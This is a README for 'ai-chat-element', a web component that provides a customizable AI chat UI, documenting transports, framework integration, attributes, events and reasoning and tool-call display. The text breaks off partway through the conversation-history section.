# ai-chat-element

[![npm version](https://img.shields.io/npm/v/ai-chat-element.svg)](https://www.npmjs.com/package/ai-chat-element)
[![bundle size](https://img.shields.io/bundlephobia/minzip/ai-chat-element?label=gzipped)](https://bundlephobia.com/package/ai-chat-element)
[![CI](https://github.com/MahmoudSr/ai-chat-element/actions/workflows/ci.yml/badge.svg)](https://github.com/MahmoudSr/ai-chat-element/actions/workflows/ci.yml)
[![license: MPL-2.0](https://img.shields.io/npm/l/ai-chat-element.svg)](./LICENSE)

A reusable, framework-agnostic **AI chat UI** as a Web Component. Drop `<ai-chat>` into **React, Angular, Vue, Svelte, or plain HTML** — it's a standard custom element, so it works everywhere.

### ▶︎ [Try it in the playground](https://ai-chat-element.dev/playground/)

Every attribute, all 66 CSS variables, every label and slot — live. Pick a preset,
tweak it, and copy the generated code straight into your app.

- 🎨 **Customizable to the corner** — **66 CSS variables, every one documented**; nothing is hardcoded. One line rebrands it (`--ai-chat-accent`); one knob rounds it (`--ai-chat-radius`); every surface has its own override when you need it.
- 🔌 **Pluggable transport** — built-in adapters for OpenAI-compatible & Anthropic APIs, or bring your own backend
- 🌊 **Streaming** token-by-token with a stop button and jump-to-latest
- 📝 **Markdown + syntax-highlighted code** with copy buttons
- 🧩 **Yours to shape** — 17 slots, 48 `::part()` hooks, sender names, timestamps, avatars, and every string (i18n-ready). No emoji by default.
- ♿ **Accessible** — polite screen-reader announcement of each settled reply
  (no token-by-token spam), a keyboard focus ring, focus that never gets dropped,
  full keyboard support, and respects `prefers-reduced-motion`
- 📦 **~98 KB gzipped**, zero peer dependencies

---

## Install

```bash
npm install ai-chat-element
```

Or use it straight from a CDN with no build step (see [Plain HTML](#plain-html) below).

---

## Quick start

Every use comes down to **two steps**:

1. **Import the package** — this registers the `<ai-chat>` element.
2. **Set a `.transport`** — this tells it which AI to talk to.

The transport is where your app talks to an AI. **The recommended, production-safe
pattern is to point at your own server endpoint**, which holds the API key and
streams text back. The browser never sees the key:

```js
import 'ai-chat-element';                    // 1. register <ai-chat>
import { functionAdapter } from 'ai-chat-element';

const chat = document.querySelector('ai-chat');
chat.transport = functionAdapter(async function* (messages, signal) {
  // Your server holds the API key and streams text back — see "Custom backend".
  const res = await fetch('/api/chat', {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify(messages),
    signal,
  });
  if (!res.ok) throw new Error(`Chat failed (${res.status})`);
  const reader = res.body.getReader();
  const decoder = new TextDecoder();
  for (;;) {
    const { done, value } = await reader.read();
    if (done) break;
    yield decoder.decode(value, { stream: true });             // yield each text chunk
  }
});
```

```html
<ai-chat></ai-chat>
```

> 🔒 **Security: never ship a raw API key in browser code.** Anything in the
> browser is visible to end users — a key placed there can be stolen and abused
> at your expense. Always keep the key on a server you control and have the
> browser talk to _that_. See [Custom backend](#custom-backend) for a complete
> server example.

The built-in `openAIAdapter` / `anthropicAdapter` take an `apiKey` directly. That
is convenient for **local development, internal tools, and talking to a keyless
local server like Ollama** — but for anything users can reach, use the
server-backed pattern above. See [Transports](#transports).

---

## Framework examples

> The examples below set an `apiKey` in the browser to stay short. That's fine for
> **local dev / keyless local servers**, but for anything users can reach, swap
> the adapter for the server-backed `functionAdapter` shown in
> [Quick start](#quick-start) / [Custom backend](#custom-backend). 🔒

### Plain HTML

```html
<!doctype html>
<ai-chat theme="auto" placeholder="Ask me anything…"></ai-chat>

<script type="module">
  // Pin the version so a future release can't change your page unannounced.
  // Drop the @0.3.0 to always get the latest (fine for a quick try, not prod).
  import 'https://esm.sh/ai-chat-element@0.7.3';
  import { openAIAdapter } from 'https://esm.sh/ai-chat-element@0.7.3';

  const chat = document.querySelector('ai-chat');
  // Local, keyless example: talk to Ollama running on your machine.
  // For a hosted app, point at your own server instead (see Custom backend).
  chat.transport = openAIAdapter({
    model: 'llama3.2',
    baseURL: 'http://localhost:11434/v1/chat/completions',
  });
</script>
```

### React

Three things trip people up in React, all shown below: you set **properties**
(like `transport`) in an effect (they're objects, not attributes); you subscribe
to the **custom events** with `addEventListener` (their names contain colons —
`ai-chat:message` — so they can't be `onXxx` props); and on **SSR frameworks**
(Next.js) the import must not run on the server (see the SSR note after this).

```tsx
'use client'; // Next.js app-router: this component must be client-only
import 'ai-chat-element';
import { functionAdapter } from 'ai-chat-element';
import type { AiChat } from 'ai-chat-element';
import { useEffect, useRef } from 'react';

export function Chat() {
  const ref = useRef<AiChat>(null);

  useEffect(() => {
    const el = ref.current;
    if (!el) return;

    // 1. Properties (transport) are set in JS, not as attributes.
    //    Talk to your own /api/chat route so the API key stays on the server.
    el.transport = functionAdapter(async function* (messages, signal) {
      const res = await fetch('/api/chat', {
        method: 'POST',
        headers: { 'content-type': 'application/json' },
        body: JSON.stringify(messages),
        signal,
      });
      if (!res.ok) throw new Error(`Chat failed (${res.status})`);
      const reader = res.body!.getReader();
      const decoder = new TextDecoder();
      for (;;) {
        const { done, value } = await reader.read();
        if (done) break;
        yield decoder.decode(value, { stream: true });
      }
    });

    // 2. Custom events use addEventListener (they aren't onXxx props).
    const onMessage = (e: Event) =>
      console.log((e as CustomEvent).detail.message);
    el.addEventListener('ai-chat:message', onMessage);
    return () => el.removeEventListener('ai-chat:message', onMessage);
  }, []);

  return <ai-chat ref={ref} theme="dark" />;
}
```

For `<ai-chat>` to typecheck in JSX, augment `React.JSX` once (see
[TypeScript](#typescript) for the full snippet).

> **Next.js / SSR — read this.** Importing `'ai-chat-element'` calls
> `customElements.define`, which only exists in the browser — importing it on the
> server throws. `'use client'` alone isn't enough, because Next.js also renders
> client components on the server. Load your `Chat` with SSR off:
>
> ```tsx
> 'use client'; // ssr: false is only allowed in a client component
> import dynamic from 'next/dynamic';
>
> const Chat = dynamic(() => import('./Chat').then((m) => m.Chat), { ssr: false });
>
> export default function Page() {
>   return <Chat />;
> }
> ```

### Vue

Tell the Vue compiler that `<ai-chat>` is a custom element (otherwise it warns
and tries to resolve it as a Vue component). In `vite.config.ts`:

```ts
vue({ template: { compilerOptions: { isCustomElement: (tag) => tag === 'ai-chat' } } });
```

Then:

```vue
<template>
  <ai-chat ref="chat" theme="auto" @ai-chat:message="onMessage" />
</template>

<script setup>
import 'ai-chat-element';
import { openAIAdapter } from 'ai-chat-element';
import { onMounted, ref } from 'vue';

const chat = ref(null);
onMounted(() => {
  chat.value.transport = openAIAdapter({ apiKey: '…', model: 'gpt-6-luna' });
});
const onMessage = (e) => console.log(e.detail.message);
</script>
```

### Angular

Add `CUSTOM_ELEMENTS_SCHEMA` where the template lives — the standalone component
itself (or the `NgModule` that declares it), not `main.ts`:

```ts
import 'ai-chat-element';
import { openAIAdapter } from 'ai-chat-element';
import {
  AfterViewInit,
  Component,
  CUSTOM_ELEMENTS_SCHEMA,
  ElementRef,
  ViewChild,
} from '@angular/core';

@Component({
  selector: 'app-chat',
  standalone: true,
  schemas: [CUSTOM_ELEMENTS_SCHEMA], // <- required so Angular allows <ai-chat>
  // Bind the dash form of an event: Angular reads `(ai-chat:message)` as a
  // global target (like `window:resize`) and refuses to compile it.
  template: `<ai-chat #chat theme="light" (ai-chat-message)="onMessage($event)"></ai-chat>`,
})
export class ChatComponent implements AfterViewInit {
  @ViewChild('chat') chat!: ElementRef;
  ngAfterViewInit() {
    this.chat.nativeElement.transport =
      openAIAdapter({ apiKey: '…', model: 'gpt-6-luna' });
  }
  onMessage(e: Event) { console.log((e as CustomEvent).detail.message); }
}
```

---

## Transports

A **transport** is anything that turns messages into a stream of tokens. Pick a built-in adapter or write your own.

> These two adapters accept an `apiKey` in the browser. Only pass a real key
> here for **local dev, internal tools, or a keyless local server** (Ollama,
> LM Studio). For a hosted app, use the server-backed [Custom backend](#custom-backend)
> pattern so the key never leaves your server. 🔒

### OpenAI-compatible (OpenAI, Ollama, LM Studio, Groq, OpenRouter, vLLM…)

```js
import { openAIAdapter } from 'ai-chat-element';

chat.transport = openAIAdapter({
  model: 'gpt-6-luna',
  apiKey: '…',                                           // dev/local only — see note above
  params: { reasoning_effort: 'low' },                   // added to the request body
  // Another server? Use its full URL and one of its models, e.g. Ollama:
  // baseURL: 'http://localhost:11434/v1/chat/completions',
  thinkTags: true,      // default; a reply that starts with <think>…</think> shows as reasoning
});
```

Reasoning (`reasoning_content` or `reasoning`, depending on the server) and
`tool_calls` in the stream show as a reasoning panel and tool-call rows on their
own — see [Reasoning & tool calls](#reasoning--tool-calls).

### Anthropic

```js
import { anthropicAdapter } from 'ai-chat-element';

chat.transport = anthropicAdapter({
  model: 'claude-sonnet-5-5',
  apiKey: '…',                // dev/local only — see note above
  maxTokens: 1024,            // Anthropic requires it; defaults to 1024
  params: {},                 // added to the request body (thinking, tools…);
                              // current Claude models reject temperature/top_p
  headers: {},                // extra request headers, e.g. for a proxy
  browserAccess: true,        // default; opts in to the CORS header needed to
                              // call Anthropic direct from a browser. Ignored
                              // when you route through your own proxy.
});
```

### Custom backend

🔒 **Recommended for production.** **The safe pattern: your server holds the API key** and streams plain text back;
the component just renders it. The browser never sees the key, so it can't be
stolen from your shipped JavaScript.

```js
import { functionAdapter } from 'ai-chat-element';

chat.transport = functionAdapter(async function* (messages, signal) {
  const res = await fetch('/api/chat', {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify(messages),
    signal,
  });
  if (!res.ok) throw new Error(`Chat failed (${res.status})`);
  const reader = res.body.getReader();
  const decoder = new TextDecoder();
  for (;;) {
    const { done, value } = await reader.read();
    if (done) break;
    yield decoder.decode(value, { stream: true }); // yield each text chunk
  }
});
```

Your `/api/chat` route is where the real provider call happens. It reads the key
from a server-side environment variable (never bundled into the browser), calls
OpenAI/Anthropic/etc., and streams the text back — for example:

```js
// app/api/chat/route.js: runs on your server only. The key never leaves it.
export async function POST(req) {
  const messages = await req.json();

  const upstream = await fetch('https://api.openai.com/v1/chat/completions', {
    method: 'POST',
    headers: {
      'content-type': 'application/json',
      authorization: `Bearer ${process.env.OPENAI_API_KEY}`,
    },
    body: JSON.stringify({
      model: 'gpt-6-luna',
      stream: true,
      // Only these two fields: the API rejects ones it doesn't know.
      messages: messages.map(({ role, content }) => ({ role, content })),
    }),
    signal: req.signal, // Stop in the chat stops the model too
  });
  if (!upstream.ok) return new Response('The AI service failed', { status: 502 });

  // OpenAI streams lines of "data: {json}". Pass on only the text.
  let rest = '';
  const text = upstream.body
    .pipeThrough(new TextDecoderStream())
    .pipeThrough(new TransformStream({
      transform(chunk, out) {
        const lines = (rest + chunk).split('\n');
        rest = lines.pop();
        for (const line of lines) {
          const data = line.startsWith('data: ') ? line.slice(6).trim() : '';
          if (!data || data === '[DONE]') continue;
          const delta = JSON.parse(data).choices[0]?.delta?.content;
          if (delta) out.enqueue(delta);
        }
      },
    }))
    .pipeThrough(new TextEncoderStream());

  return new Response(text, { headers: { 'content-type': 'text/plain; charset=utf-8' } });
}
```

---

## Attributes & properties

| Attribute          | Type                        | Default | Description                                                                       |
| ------------------ | --------------------------- | ------- | --------------------------------------------------------------------------------- |
| `theme`            | `auto` \| `light` \| `dark` | `auto`  | Color mode; `auto` follows the OS.                                                |
| `placeholder`      | string                      | `Send a message…` | Input placeholder text.                                                 |
| `empty-heading`    | string                      | —       | Heading shown when there are no messages.                                         |
| `empty-body`       | string                      | —       | Secondary line under the empty heading.                                           |
| `show-names`       | boolean                     | `true`  | Show the sender name above each message.                                          |
| `show-timestamps`  | boolean                     | `true`  | Show a time (e.g. "3:45 PM") next to the name.                                    |
| `assistant-bubble` | boolean                     | `false` | Wrap AI messages in a bubble. Off = borderless plain text (ChatGPT/Claude style). |
| `show-header`      | boolean                     | `false` | Show the built-in header bar (title + new-chat button).                           |
| `show-clear`       | boolean                     | `false` | Show the New/Clear-chat button (in the header, or floating top-right).            |
| `show-retry`       | boolean                     | `true`  | Show a Retry button on a failed message that re-sends the last user turn.         |
| `show-copy`        | boolean                     | `true`  | Show a Copy button in the per-message actions row (both roles).                    |
| `show-edit`        | boolean                     | `false` | Show an Edit button on **user** messages; confirming fires `ai-chat:message-edit`. |
| `show-aside`       | boolean                     | `false` | Show the sidebar column (fill the `aside` slot with your history list).           |
| `aside-side`       | `left` \| `right`           | `left`  | Which side the sidebar sits on.                                                   |
| `aside-breakpoint` | number (px)                 | `560`   | Below this width **of the chat itself**, the sidebar becomes a drawer opened by a toggle. `0` never collapses. See [On a narrow chat](#on-a-narrow-chat-the-sidebar-is-a-drawer). |
| `aside-open`       | boolean                     | `false` | Whether the drawer is open (narrow chat only). Set it from your own button; reflected. |
| `hide-aside-toggle`| boolean                     | `false` | Keep the drawer but hide the built-in toggle (bring your own trigger). |
| `system-prompt`    | string                      | —       | Prepended to every request (not shown in UI).                                     |
| `disabled`         | boolean                     | `false` | Disables the input.                                                               |
| `allow-attachments`| boolean                     | `false` | Enable file/image attachments (attach button + drag-drop + paste). See [Attachments](#attachments). |
| `hide-attach-button` | boolean                   | `false` | Keep paste/drop but hide the built-in attach button (bring your own trigger). |
| `accept`           | string                      | `image/*` | Which file types the picker/drop/paste accepts (standard `accept` form). |
| `max-attachments`  | number                      | `5`     | Max attachments per message.                                                      |
| `max-attachment-size` | number (bytes)           | `0`     | Max size per file; `0` = no cap.                                                  |
| `conversation-id`  | string                      | —       | Your key for the conversation on screen. Echoed back on `ai-chat:background-message` so you know which conversation a background reply belongs to. See [Background streaming](#background-streaming). |
| `abort-on-switch`  | boolean                     | `false` | Cancel an in-flight reply when the conversation is switched or cleared, instead of letting it finish in the background. |
| `allow-images`     | boolean                     | `false` | Render images inside replies. Off, an image shows as its alt text and nothing in a reply loads a URL. See [Images in replies](#images-in-replies). |
| `assistant-avatar-src` | string (URL)            | —       | Image for the assistant's avatar on every reply. Wins over the `assistant-avatar` slot. |
| `user-avatar-src`  | string (URL)                | —       | Image for the user's avatar on every user message. Wins over the `user-avatar` slot. |
| `has-earlier`      | boolean                     | `false` | There are older messages than `.messages` holds: shows "Load earlier messages" at the top and fires `ai-chat:load-earlier`. See [Long conversations](#long-conversations-load-earlier). |
| `load-earlier`     | `scroll` \| `button`        | `scroll` | With `has-earlier`: `scroll` loads as the reader nears the top (the button is there too, for keyboard users); `button` loads only on a click. |
| `reasoning`        | `collapsed` \| `expanded` \| `hidden` | `collapsed` | How a reply's reasoning ("thinking") shows: a one-line "Thought for 12s" the reader can open, open from the start, or not at all. The reader's own open/close wins. |
| `tools`            | `collapsed` \| `expanded` \| `hidden` | `collapsed` | How a reply's tool calls show: one row each that opens to the input and result, open from the start, or not at all. Errors show either way. |
| `image-hosts`      | string (space-separated)    | —       | With `allow-images`, the URL prefixes images may load from (e.g. `https://cdn.example.com/`). Only `https:` ever loads. Also settable as an array property `.imageHosts`. |

To turn a boolean attribute off, set it to `"false"` (e.g. `show-timestamps="false"`).

Set via JS only (they hold objects/arrays):

| Property     | Type                  | Description                                        |
| ------------ | --------------------- | -------------------------------------------------- |
| `.transport` | `ChatTransport`       | **Required.** The backend to talk to.              |
| `.messages`  | `ChatMessage[]`       | The conversation (read or seed it).                |
| `.labels`    | `Partial<ChatLabels>` | Override any UI/accessibility strings (see below). |
| `.messageActions` | `(message: ChatMessage) => MessageAction[]` | Your own buttons in each message's actions row. See [Message actions](#message-actions-copy--edit). |
| `.renderTool` | `(tool: ToolStep, message: ChatMessage) => Node \| null` | Render a tool call's result yourself (a chart, a map) instead of the JSON. Return `null` for the default. Called once per change of that call, not per token. |
| `.imageHosts` | `string[]`           | Same as the `image-hosts` attribute. |

**Methods:**

| Method                    | Returns              | Notes                                                          |
| ------------------------- | -------------------- | -------------------------------------------------------------- |
| `send(text, attachments?)` | `Promise<boolean>`  | Sends a user turn and streams the reply. Resolves `true` when the turn ran, `false` if it was a no-op (empty text **and** no attachments, or no transport set). Resolves only **after** the stream settles. |
| `retry()`                 | `Promise<boolean>`   | Re-sends the last user turn (e.g. after an error). Same resolution semantics as `send`. |
| `addMessage(role, content)` | `ChatMessage`      | Appends a message to `.messages` **without** sending it — returns the created message (with its generated `id`). Use it to seed history. |
| `stop()`                  | `void`               | Aborts the in-flight stream, if any. Always cancels — unlike a conversation switch, this is the user saying they don't want the reply. |
| `clear()`                 | `void`               | Empties the conversation and the composer draft. An in-flight reply keeps generating in the background (see [Background streaming](#background-streaming)) unless `abort-on-switch` is set. |
| `openFilePicker()`        | `void`               | Opens the native file picker (for use with `hide-attach-button` + your own trigger). No-op unless `allow-attachments` is set. |
| `prependMessages(older)`  | `Promise<void>`      | Adds older messages **above** the conversation — your answer to `ai-chat:load-earlier` — keeping what the reader sees in place. Call it with `[]` when nothing came back (or the load failed) to re-enable the control. |
| `isGenerating(id)`        | `boolean`            | Whether the conversation with that `conversation-id` has a reply still generating in the background. Use it to mark a row in your history list. |

**Events** (all `bubbles: true, composed: true`; read `e.detail`). Each also
fires with a dash instead of the colon — `ai-chat-message`, `ai-chat-new-chat`,
… — same detail; cancelling either cancels both. Use the dash form in
framework templates (Angular can't bind a colon name).

| Event             | `detail`                    | When / notes                                                        |
| ----------------- | --------------------------- | ------------------------------------------------------------------- |
| `ai-chat:submit`  | `{ content: string, attachments: Attachment[] }` | Fires when the user sends, before the request goes out. `attachments` is `[]` unless files were attached. |
| `ai-chat:message` | `{ message: ChatMessage }`  | Once per completed reply — **only when it has content or steps** (empty/failed turns don't fire). The `message` carries `finishReason` / `usage` when reported, and `steps` (reasoning, tool calls) when there were any. |
| `ai-chat:error`   | `{ error: string }`         | Transport failure; `error` is a human-readable message.             |
| `ai-chat:new-chat`| `{ messages: ChatMessage[] }` | Fires when the New-chat button is clicked, **before** clearing. **Cancelable** — call `e.preventDefault()` to keep the current conversation. `messages` is the conversation about to be cleared. |
| `ai-chat:attach`  | `{ attachments: Attachment[] }` | Fires when files are picked/dropped/pasted, after they pass validation. **Cancelable** — `e.preventDefault()` removes them from the tray (you're handling them yourself). Mutate `attachment.url` here to swap in an uploaded URL before send. |
| `ai-chat:attach-rejected` | `{ file: File, reason: 'type' \| 'size' \| 'too-many', message: string }` | Fires when a picked file is rejected by `accept` / `max-attachment-size` / `max-attachments`. |
| `ai-chat:message-edit` | `{ index: number, message: ChatMessage, newContent: string }` | Fires when the user confirms an inline edit (`show-edit`, user messages only). **The component does not change `.messages`** — you decide what edit means. The usual ChatGPT behaviour is to truncate from `index` and resend `newContent`. |
| `ai-chat:preview` | `{ attachment: Attachment }` | Fires when an image (staged in the composer or already sent) is clicked. **Cancelable** — `e.preventDefault()` suppresses the built-in overlay so you can open your own lightbox/gallery. |
| `ai-chat:aside-toggle` | `{ open: boolean }` | The reader opened or closed the sidebar drawer (toggle, backdrop, Esc, or a conversation switch). |
| `ai-chat:message-action` | `{ actionId: string, message: ChatMessage, index: number }` | One of your `messageActions` buttons was pressed. |
| `ai-chat:attachment-click` | `{ attachment: Attachment, message: ChatMessage, index: number }` | A file card was pressed. **Cancelable** — on a card with a URL, `e.preventDefault()` stops the download. A card without a URL does nothing else, so this is where you make the file. See [Files in a reply](#files-in-a-reply). |
| `ai-chat:load-earlier` | `{ conversationId: string \| null, oldest: ChatMessage }` | The reader asked for older messages (`has-earlier`): scrolled near the top, or pressed the button. Fires once until you call `prependMessages()`. `oldest` is your paging cursor. |
| `ai-chat:background-message` | `{ conversationId: string \| null, message: ChatMessage, done: boolean }` | A reply is still streaming for a conversation you've switched away from. Fires per token with `done: false`, then once with `done: true` when it settles (including on error — check `message.error`). `conversationId` is whatever `conversation-id` held when that turn was sent. See [Background streaming](#background-streaming). |

`ai-chat:message` fires once per completed assistant turn — but **only when the
reply has content** (or [steps](#reasoning--tool-calls): a turn of only tool
calls counts). Empty responses and failed turns don't fire it, so if you
persist on this event you won't save blank/ghost messages.

```js
chat.addEventListener('ai-chat:message', (e) => console.log(e.detail.message));
```

### Finish reason & token usage

When the transport reports them, the settled message carries two optional
fields — surfaced identically for OpenAI and Anthropic, so you write one check
regardless of backend:

| Field                  | Type          | Notes                                                        |
| ---------------------- | ------------- | ------------------------------------------------------------ |
| `message.finishReason` | `FinishReason`| Why generation stopped, normalized (see below).              |
| `message.usage`        | `TokenUsage`  | `{ inputTokens?, outputTokens? }` when the provider sends them.|

`FinishReason` is one normalized vocabulary across providers:
`'stop'` (finished naturally), `'length'` (**truncated at the token limit**),
`'content_filter'` (blocked by safety), `'tool_calls'` (stopped to call a tool),
or `'other'`. Both fields are optional — a provider or local server that doesn't
report them (e.g. some Ollama builds) simply leaves them `undefined`.

```js
chat.addEventListener('ai-chat:message', (e) => {
  const { content, finishReason, usage } = e.detail.message;
  if (finishReason === 'length') showBanner('Reply was cut off — hit continue.');
  if (usage) console.log(`${usage.inputTokens} in / ${usage.outputTokens} out`);
});
```

Building a **custom transport**? Attach the same metadata to your `done` chunk
and it flows through unchanged:

```js
yield { type: 'done', finishReason: 'stop', usage: { inputTokens: 12, outputTokens: 34 } };
```

The OpenAI adapter opts into usage reporting for you (it sends
`stream_options: { include_usage: true }`); you don't pass anything.

### Reasoning & tool calls

Reasoning models and agents do more than write an answer: they think, and they
call tools. The chat shows both, in the order they happened:

- **Reasoning** — a one-line **"Thinking… 4s"** while the model thinks, then
  **"Thought for 12s"**. Collapsed by default; the reader opens it to read the
  reasoning in a quieter column.
- **Tool calls** — one row per call: a status icon, the tool's name, its state
  (*Preparing… / Running… / Done / Failed*) and how long it took. It opens to
  the call's **Input** and **Result** as highlighted JSON with a copy button. A
  failed call shows its error without being opened.

```
Thought for 3s ˅
✓ get_weather   Done                            2s ˅
It's 24°C and clear in Beirut. Let me check the forecast.
✓ get_forecast  Done                            1s ˅
The next three days cool off slightly.
```

**With the built-in adapters it's automatic.** Nothing to configure:

- `anthropicAdapter` — thinking blocks (turn thinking on with `params`; on
  current Claude models that is
  `params: { thinking: { type: 'adaptive', display: 'summarized' } }` plus a
  bigger `maxTokens` than the 1024 default. Without `display: 'summarized'` the
  thinking text comes back empty and the panel only says "Thinking…"), `tool_use`,
  and Anthropic's server tools (web search, code execution) and MCP calls, which
  arrive with their results.
- `openAIAdapter` — `reasoning_content` / `reasoning` fields (DeepSeek, vLLM,
  LM Studio, OpenRouter, Ollama), `tool_calls`, and a reply that starts with
  `<think>…</think>` (models that think inline; `thinkTags: false` turns that off).

The adapters only **show** tool calls. Running a tool for your app is your
backend's job — and that's the usual setup: your server runs the agent loop and
streams what happens.

**From your own backend**, yield chunks instead of (or alongside) plain text:

```js
chat.transport = functionAdapter(async function* (messages, signal) {
  yield { type: 'reasoning', delta: 'The user wants the weather. ' };
  yield { type: 'tool', id: 'call_1', name: 'get_weather', args: { city: 'Beirut' } };
  const weather = await getWeather('Beirut');          // your code
  yield { type: 'tool', id: 'call_1', output: weather }; // same id: updates the row
  yield `It's ${weather.tempC}°C in Beirut.`;           // plain strings are the answer
});
```

| Chunk | What it does |
| --- | --- |
| `{ type: 'reasoning', delta, redacted? }` | Adds to the reasoning in progress. Answer text or a tool call since starts a new reasoning step. An empty `delta` just marks "thinking started" (e.g. when the provider hides the text). |
| `{ type: 'tool', id, name?, title?, args?, argsDelta?, state?, output?, error? }` | Creates the call with this `id`, or updates it. Send it as often as you like: when it starts, as arguments stream (`argsDelta`), when it runs, and with its `output` or `error`. Without a `state`, an `error` means `error`, an `output` means `success`, and a new call starts `running`. `title` is a friendlier label shown instead of `name`. |

Streaming from a server over plain HTTP? Send one JSON chunk per line and turn
each line back into a chunk:

```js
chat.transport = functionAdapter(async function* (messages, signal) {
  const res = await fetch('/api/agent', { method: 'POST', signal, body: JSON.stringify(messages) });
  const reader = res.body.pipeThrough(new TextDecoderStream()).getReader();
  let buffer = '';
  for (;;) {
    const { done, value } = await reader.read();
    if (done) break;
    buffer += value;
    const lines = buffer.split('\n');
    buffer = lines.pop();
    for (const line of lines) if (line.trim()) yield JSON.parse(line); // a StreamChunk, or a string
  }
});
```

**What you store.** The steps land on the message as `message.steps` (in order,
each with `at` — where in the answer text it happened). `message.content` stays
the whole answer text on its own, so copy, edit and retry work as before.
Persist `steps` with the message and the conversation reopens with its reasoning
and tool rows. A turn of only tool calls still fires `ai-chat:message`. What's
sent back to the model is unchanged: the text, not the steps.

**Showing it your way.**

- `reasoning="collapsed|expanded|hidden"` and `tools="collapsed|expanded|hidden"`
  — collapsed (default), open from the start, or not shown. The reader's own
  open/close always wins.
- `chat.renderTool` — draw a result yourself (a chart, a map, a card) instead of
  the JSON. Return a DOM node, or `null` for the default. It's called once per
  change of that call, not per token, so returning a fresh element is fine:

  ```js
  chat.renderTool = (tool) =>
    tool.name === 'sales_by_month' && tool.state === 'success'
      ? makeBarChart(tool.output) // any element, from any framework
      : null;
  ```

- Theme it with the reasoning and tool variables (`--ai-chat-reasoning-color`,
  `--ai-chat-tool-bg`, … — all listed under [All CSS variables](#all-css-variables)) and
  the `reasoning*` / `tool*` parts; every string (*Thinking…*, *Thought for
  {duration}*, *Running…*, *Not run*…) is a label.

---

## Names, timestamps & avatars

Above each message the component shows a **sender name** and a **timestamp** — both on by default, both toggleable, and the names are fully customizable.

```html
<!-- Turn either off via the attribute -->
<ai-chat show-timestamps="false"></ai-chat>
```

```js
// Rename the sender labels (defaults are "You" and "AI bot")
chat.labels = { userName: 'You', assistantName: 'Acme Assistant' };
```

**Avatars are opt-in** (no emoji by default). Drop any content into the `assistant-avatar` / `user-avatar` slots — an `<img>`, an inline SVG, initials, or an emoji:

```html
<ai-chat>
  <img slot="assistant-avatar" src="/bot.png" alt="" />
  <span slot="user-avatar">ME</span>
</ai-chat>
```

For a picture, the simplest is a URL — no slot needed:

```html
<ai-chat assistant-avatar-src="/bot.png" user-avatar-src="/me.png"></ai-chat>
```

> **Slotted avatars are cloned.** One slotted node can't appear in every
> message, so each message gets a **copy** inside the shadow DOM — where your
> page's CSS can't reach. Plain `<img>`, initials and self-styled inline SVG
> work; a framework component styled by page CSS (an Angular/React avatar
> component) renders **blank**. Use `assistant-avatar-src` / `user-avatar-src`
> for those, or slot an `<img>` of it. The tile behind the picture is
> `--ai-chat-avatar-bg` (`transparent` for a shaped picture).

Other slots: `send-icon`, `stop-icon`, `jump-icon`, `clear-icon`, `retry-icon`,
`error-icon`, `empty-icon`, `aside-toggle-icon`, `empty` (replace the whole empty state), `header`
(replace the whole top bar), `aside` (the history sidebar), and
`composer-actions-start` / `composer-actions-end` (drop buttons into the input's
action row — see below).

### Message style

By default, **AI messages render as borderless plain text** (ChatGPT/Claude
style) while user messages sit in a bubble. To put the AI messages in a bubble
too, add `assistant-bubble`:

```html
<ai-chat assistant-bubble></ai-chat>
```

---

## Header, new chat & retry

Optional conversation chrome — all off-by-default except retry, all customizable.

```html
<!-- Chat-column header bar with a title -->
<ai-chat show-header></ai-chat>

<!-- New-chat button. With a sidebar it's a full-width button atop the sidebar;
     without one it's a small icon in the header (or floating top-right). -->
<ai-chat show-aside show-clear></ai-chat>
```

The **New-chat button** fires a cancelable **`ai-chat:new-chat`** event (with the
outgoing `messages` so you can save them) and then clears the conversation — see
[Conversation history](#conversation-history-sidebar). Where it appears depends on
layout, matching ChatGPT/Claude:

- **With a sidebar** (`show-aside`): a full-width “+ New chat” button pinned to the
  top of the sidebar.
- **Without a sidebar**: a compact icon button in the header (if `show-header`),
  otherwise floating over the top-right of the messages.

The **header spans the chat column only** — never across the sidebar. Replace it
wholesale with the `header` slot (still inside the shadow DOM, so your theming
applies). Your content keeps the bar's frame — same padding, same bottom divider,
vertically centered — so you only lay out what's inside it:

```html
<ai-chat show-header>
  <div slot="header" style="display:flex;justify-content:space-between">
    <strong>Acme Assistant</strong>
    <select><option>gpt-6-luna</option></select>
  </div>
</ai-chat>
```

The **Retry button** appears on a failed message and re-sends the last user turn
(also callable as `chat.retry()`); turn it off with `show-retry="false"`.

Rename the built-in strings via `labels`: `headerTitle`, `clearChat`, `retry`.

### Message actions (copy / edit)

Hovering a message reveals an actions row under it. **Copy** is built in and on
by default (both roles); **Edit** is opt-in via `show-edit` and appears on **user
messages only** — you never edit the assistant's words.

```html
<ai-chat show-edit></ai-chat>
```

Editing turns the bubble itself into an input. On confirm the component fires
`ai-chat:message-edit` and **does not touch `.messages`** — the conversation is
your data, so you decide what an edit means. The conventional behaviour (what
ChatGPT/Claude do) is to drop everything from that turn onward and resend:

```js
chat.addEventListener('ai-chat:message-edit', (e) => {
  const { index, newContent } = e.detail;
  chat.messages = chat.messages.slice(0, index); // drop the edited turn + all after
  chat.send(newContent);                          // resend → fresh reply
});
```

Prefer editing in place, or branching the conversation instead? Handle the event
however you like — that's the point of it being a hook rather than a behaviour.

**Your own actions.** Add buttons to the row — "Download as Excel", "Regenerate",
thumbs up/down — with `messageActions`, a function called per message that
returns the buttons for it (or `[]`). Pressing one fires `ai-chat:message-action`:

```js
const excel = '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M12 3v12m0 0-4-4m4 4 4-4M5 21h14"/></svg>';

chat.messageActions = (message) =>
  message.role === 'assistant' && message.content.includes('|')
    ? [{ id: 'excel', label: 'Download as Excel', icon: excel }]
    : [];

chat.addEventListener('ai-chat:message-action', (e) => {
  const { actionId, message, index } = e.detail;
  if (actionId === 'excel') downloadExcel(message);
});
```

Each action is `{ id, label, icon?, disabled? }`: `label` is the tooltip and
accessible name (and the visible text when there's no `icon`); `icon` is SVG
markup (sanitized; `currentColor` follows the theme). The function runs on every
render of the row, so assign a new one when what it returns depends on state that
changed. Style them with `::part(custom-action)`.

Turn copy off with `show-copy="false"`; restyle both via the `action-button`,
`copy-button` and `edit-button` parts, swap the icons with the `copy-icon` /
`edit-icon` slots, and rename the strings via the `copyMessage`, `edit`,
`saveEdit` and `cancelEdit` labels. After a copy the button shows a tick for a
moment and reads the `copied` label; swap the tick with the `copied-icon` slot.

---

## Conversation history (sidebar)

The component renders **one** conversation and, on purpose, does **not** store a
